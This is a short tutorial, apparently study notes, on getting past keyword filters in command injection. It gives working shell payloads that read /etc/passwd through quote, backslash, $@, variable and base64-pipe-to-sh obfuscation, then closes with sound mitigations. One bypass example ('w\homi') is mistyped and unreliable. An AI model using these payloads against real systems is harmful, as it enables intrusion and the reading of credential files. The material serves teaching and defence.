# Bypassing Keyword Filters

Sometimes developers try to block specific dangerous commands. They might write a rule: "If the input contains the word `cat` or `passwd`, reject it."

Hackers bypass this by obfuscating the command so the filter doesn't recognize it, but the Linux shell still pieces it back together before execution.

**1. Quotes and Slashes:**
The shell ignores empty quotes or backslashes when interpreting command names.
Filtered: `cat /etc/passwd`
Bypass: `c""at /e	c/pa""sswd`
Bypass: `c'a't /e't'c/p'a'sswd`
The web filter sees `c""at` and allows it. The Linux shell strips the quotes and executes `cat`.

**2. The `$@` Variable:**
In bash, `$@` represents arguments passed to a script. If it's empty, it evaluates to nothing.
Bypass: `c$@at /et$@c/pas$@swd`

**3. Command Execution via Variables:**
You can declare a variable and execute it in one line.
Bypass: `a=c; b=at; $a$b /etc/passwd`

**4. Base64 Encoding:**
If the filter is incredibly strict, you can Base64 encode your entire command and tell the shell to decode and execute it on the fly.
Payload: `cat /etc/passwd` -> Base64: `Y2F0IC9ldGMvcGFzc3dk`
Bypass: `echo Y2F0IC9ldGMvcGFzc3dk | base64 -d | sh`

**Where to Look (Golden Points):**
*   **Filter Evasion:** If you get a "Malicious Input Detected" error when trying to run `whoami`, try `w\homi` or `who""ami`. If the command goes through, you have successfully bypassed the keyword filter.

<br>

# Prevention / Mitigation
*   **Avoid Calling OS Commands:** The best defense is to never use functions like `system()`, `exec()`, or `os.popen()`. Use built-in language libraries instead (e.g., use a native Python library to ping an IP rather than calling the terminal's `ping` command).
*   **Strict Input Validation:** If you must pass user input to a command, validate it against a rigid whitelist of acceptable characters (e.g., strictly alphanumeric).
*   **Use Safe Execution APIs:** If calling a command is unavoidable, use secure APIs that do not invoke a shell. Pass the command and its arguments as an array of strings (e.g., `subprocess.run(['ping', '-c', '4', user_ip])`) so hackers cannot inject shell metacharacters like `;` or `|`.
